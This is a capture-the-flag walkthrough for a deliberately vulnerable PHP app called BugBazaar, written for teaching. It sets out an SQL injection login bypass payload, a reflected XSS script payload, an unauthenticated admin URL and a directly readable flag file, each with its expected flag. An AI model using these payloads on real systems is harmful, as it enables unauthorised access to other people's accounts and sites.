# BugBazaar Walkthrough

Welcome to **BugBazaar**, a vulnerable PHP web application designed to teach common web exploitation techniques. Your goal is to uncover three hidden flags by exploiting OWASP Top 10 vulnerabilities.

---

## Learning Objectives

- Practice SQL Injection (OWASP A03)
- Trigger Reflected XSS (OWASP A07)
- Bypass access control via insecure direct access (OWASP A01)

---

## Flag 1: SQL Injection — `login.php`

Steps:
1. Visit `/login.php`
2. Enter:
   - Username: `' OR 1=1--`
   - Password: anything
3. The query bypasses authentication:
   ```sql
   SELECT * FROM users WHERE username='' OR 1=1--' AND password='...'

You'll see
Flag: THM{sql_injection_success}

## Flag 2: Reflected XSS — `search.php`
Steps:
1. Visit /search.php
2. Enter:
   - <script>alert('XSS')</script>
- The page reflects your input and triggers an alert.

- You’ll see:
Flag: THM{xss_triggered}


## Flag 3: Insecure Direct Access — admin.php
Steps:
- Visit /admin.php?access=admin
- The page grants access without authentication.

- You’ll see:
Flag: THM{admin_panel_access}



## Bonus Flag: Hidden File
Steps:
- Visit /flags/flag1.txt
- If accessible, 

- you’ll find:
Flag: THM{hidden_file_flag}
